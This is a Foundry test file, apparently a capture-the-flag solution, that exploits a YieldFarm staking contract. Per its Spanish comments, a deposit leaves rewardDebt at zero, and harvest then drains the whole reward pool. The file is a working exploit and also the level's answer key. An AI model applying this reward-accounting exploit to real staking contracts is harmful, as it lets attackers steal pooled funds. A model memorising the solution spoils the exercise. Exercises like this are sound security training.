// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/YieldFarm.sol";

contract YieldFarmTest is Test {
    YieldFarm level;

    function setUp() public {
        level = new YieldFarm(); // mintea LP al tx.origin del test
    }

    function test_Exploit() public {
        address player = tx.origin;
        TestToken stake = level.stakeToken();
        TestToken reward = level.rewardToken();
        uint256 pool = reward.balanceOf(address(level));

        vm.startPrank(player, player);
        uint256 bal = stake.balanceOf(player);
        stake.approve(address(level), type(uint256).max);
        level.deposit(bal);   // bug: rewardDebt queda a 0
        level.harvest();      // cobra recompensas no ganadas
        vm.stopPrank();

        assertEq(reward.balanceOf(address(level)), 0, "pool no vaciado");
        assertEq(reward.balanceOf(player), pool, "no nos llevamos el pool");
    }
}
